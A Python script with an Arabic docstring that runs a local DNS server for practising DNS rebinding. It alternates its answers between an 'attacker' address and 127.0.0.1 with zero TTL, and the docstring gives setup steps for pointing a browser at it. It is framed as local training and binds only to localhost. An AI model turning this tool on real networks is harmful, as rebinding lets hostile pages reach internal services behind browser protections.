#!/usr/bin/env python3
"""DNS server صغير للريبايند — للتدريب المحلي فقط.

بيرد على أي استعلام A بتبديل بين عنوانين: الأول (عنوان "المهاجم" اللي بتختاره)
والتاني 127.0.0.1. TTL = 0 عشان المتصفح ما يخزّنش النتيجة.

التشغيل (محتاج صلاحية على البورت 53):
    sudo python3 rebind_dns.py --first 127.0.0.2 --second 127.0.0.1
على ويندوز: شغّله كـAdministrator، وبعدين غيّر DNS الأنترنت كارت لـ127.0.0.1.

بعد كده افتح: http://rebind.test:8081/private
جرّب مرتين ورا بعض — الرد بيختلف لأن العنوان بيتغيّر.
"""
import argparse
import socket
import struct
import threading

def parse_qname(data, offset=12):
    labels = []
    while True:
        length = data[offset]
        if length == 0:
            offset += 1
            break
        labels.append(data[offset + 1:offset + 1 + length].decode("ascii", "ignore"))
        offset += 1 + length
    return ".".join(labels), offset

def build_response(query, ip):
    qname, end = parse_qname(query)
    question = query[12:end + 4]
    tid = query[0:2]
    flags = b"\x81\x80"          # standard response, no error
    counts = b"\x00\x01\x00\x01\x00\x00\x00\x00"
    header = tid + flags + counts
    answer = b"\xc0\x0c" + b"\x00\x01\x00\x01" + struct.pack(">I", 0) + struct.pack(">H", 4)
    answer += socket.inet_aton(ip)
    return header + question + answer

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--first", default="127.0.0.2", help="العنوان الأول (المهاجم)")
    ap.add_argument("--second", default="127.0.0.1", help="العنوان التاني (الهدف المحلي)")
    ap.add_argument("--port", type=int, default=53)
    args = ap.parse_args()

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("127.0.0.1", args.port))
    print(f"[rebind] listening on 127.0.0.1:{args.port} — alternating {args.first} / {args.second}")

    state = {"n": 0}
    lock = threading.Lock()

    while True:
        data, addr = sock.recvfrom(512)
        if len(data) < 12:
            continue
        try:
            qname, _ = parse_qname(data)
        except Exception:
            continue
        with lock:
            ip = args.first if state["n"] % 2 == 0 else args.second
            state["n"] += 1
        print(f"[rebind] {qname} -> {ip}")
        sock.sendto(build_response(data, ip), addr)

if __name__ == "__main__":
    main()
